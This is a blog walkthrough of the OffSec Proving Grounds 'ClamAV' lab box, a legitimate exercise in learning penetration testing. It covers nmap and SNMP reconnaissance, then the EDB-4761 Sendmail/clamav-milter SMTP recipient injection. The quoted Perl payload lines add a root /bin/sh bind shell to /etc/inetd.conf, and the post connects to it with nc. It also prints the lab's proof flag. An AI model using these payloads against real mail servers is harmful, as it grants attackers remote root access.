---
layout: post
title: "Offsec Proving Grounds - Clamav Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-11-22
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux]
img: ":2025-11-22-clamav/Pasted-image-20251122133738.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# ClamAV — Proving Grounds

**IP:** 192.168.170.42
**OS:** Debian Linux (Sarge / 2.6.8 kernel — legacy box)
**Stack:** Sendmail 8.13.4 / clamav-milter / inetd
**Vulnerability chain:** clamav-milter running in `--black-hole-mode` with Sendmail → EDB-4761 SMTP recipient address injection → appends bind shell entry to `/etc/inetd.conf` → restarts inetd → `nc` to port 31337 → root shell (no privilege escalation required)

---

## 1. Overview

ClamAV is a legacy Debian box where the name is the hint: ClamAV's mail filter (`clamav-milter`) is running alongside Sendmail in a dangerous configuration mode. The vulnerability is EDB-4761, a 2007 exploit that abuses how clamav-milter processes recipient addresses in black-hole mode — the recipient field is passed to a shell command without sanitisation, allowing SMTP injection. The payload appends a root bind shell to `/etc/inetd.conf` and restarts the service. The exploit lands directly as root; no privilege escalation is needed.

This is an old-school technique worth knowing: SMTP header injection as a command execution vector was a real class of bugs in early 2000s mail infrastructure.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
nmap -p- -sV -sC -A 192.168.170.42
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 3.8.1p1 (Debian Sarge) |
| 25 | SMTP | Sendmail 8.13.4 |
| 80 | HTTP | Apache 1.3.33 (Debian) |
| 139/445 | SMB | Samba 3.0.14a-Debian |
| 199 | SNMP | Linux SNMP multiplexer |
| 60000 | SSH | OpenSSH 3.8.1p1 (bind shell post-exploit) |

The OpenSSH version (3.8.1p1) and Apache version (1.3.33) immediately signal this is a very old system. Sendmail on port 25 is the target.

### 2.2 SMTP Enumeration

```bash
nmap --script=smtp* -p 25 192.168.170.42
```

```
smtp-open-relay: Server is an open relay (13/16 tests)
smtp-enum-users: root
```

The server is an open relay and confirms the `root` user exists via SMTP `EXPN`.

### 2.3 SNMP Enumeration

```bash
snmp-check 192.168.170.42
```

Sifting through the process list in the SNMP output revealed the critical service configuration:

```
clamav-milter  /usr/local/sbin/clamav-milter --black-hole-mode -l -o -q /var/run/clamav/clamav-milter.ctl
```

`--black-hole-mode` is the dangerous flag. In this mode, clamav-milter silently discards emails it considers infected — but the way it processes recipient addresses in this mode makes it vulnerable to command injection.

---

## 3. Vulnerability Identification

### EDB-4761 — Sendmail + clamav-milter remote root via SMTP injection

When clamav-milter operates in black-hole mode, it passes the recipient address from a `RCPT TO:` command through to a shell operation without sanitising special characters. By crafting a recipient address like:

```
<nobody+"|<shell command>"@localhost>
```

The shell command embedded after the `+` pipe character is executed by the system. Because clamav-milter and Sendmail run as root, the injected command runs as root.

The exploit (EDB-4761) uses two injected commands:
1. Append a new service entry to `/etc/inetd.conf` — a TCP bind shell on port 31337 running as root
2. Restart inetd to activate the new entry

---

## 4. Exploitation

### Step 1 — Run the clamav-milter SMTP injection exploit

The public Perl exploit (EDB-4761) automates both injections:

```perl
# Key payload lines from 4761.pl:
print $sock "rcpt to: <nobody+\"|echo '31337 stream tcp nowait root /bin/sh -i' >> /etc/inetd.conf\"@localhost>\r\n";
print $sock "rcpt to: <nobody+\"|/etc/init.d/inetd restart\"@localhost>\r\n";
```

```bash
chmod +x 4761.pl
./4761.pl 192.168.170.42
```

```
Sendmail w/ clamav-milter Remote Root Exploit
Copyright (C) 2007 Eliteboy
Attacking 192.168.170.42...
220 localhost.localdomain ESMTP Sendmail 8.13.4...
250 2.1.5 <nobody+"|echo '31337 stream tcp nowait root /bin/sh -i' >> /etc/inetd.conf">... Recipient ok
250 2.1.5 <nobody+"|/etc/init.d/inetd restart">... Recipient ok
250 2.0.0 Message accepted for delivery
```

### Step 2 — Connect to the bind shell

```bash
nc -nv 192.168.170.42 31337
```

```
whoami
root
```

Root shell obtained directly — no privilege escalation required.

**Why it works:** clamav-milter in black-hole mode extracts the local part of the recipient address (the section before `@`) and passes it to a shell command for processing. The `+` delimiter and pipe character `|` break out of the intended string and inject arbitrary commands. Because the milter process runs as root to interact with Sendmail's socket, both injected commands — the `echo` to `/etc/inetd.conf` and the `inetd restart` — execute with root privileges. inetd then binds port 31337 as a root shell service that any client can connect to.

---

## 5. Proof

```bash
hostname && whoami && cat /root/proof.txt && ifconfig
```

```
0xbabe
root
f7d385d18ada8eb42526dba5275bff83

ens160: inet 192.168.170.42
```

---

## 6. What I Learned

**What worked:**
- SNMP enumeration was the key step — the process list from `snmp-check` revealed `clamav-milter --black-hole-mode`, which directly identified the vulnerability. Without SNMP, the attack surface looks like a generic Sendmail box
- Checking EDB for the exact service name + version. "Sendmail clamav-milter" as a search term returns EDB-4761 immediately

**Key takeaway:**
SNMP (UDP 161) is easy to miss if you only run TCP scans — always follow up with `snmp-check` or `snmpwalk` against UDP 161 on boxes where the OS or services feel old. Process lists from SNMP can reveal running daemons that don't have open TCP ports and wouldn't otherwise appear in enumeration. The clamav-milter injection technique is a good example of the class of vulnerabilities where mail server recipient processing becomes a shell execution path — SMTP injection as command execution was a real attack category in legacy infrastructure.

---

## 7. References

- EDB-4761 — Sendmail with clamav-milter Remote Root Exploit (2007)
- clamav-milter `--black-hole-mode` SMTP recipient injection
- SNMP process enumeration via `snmp-check`
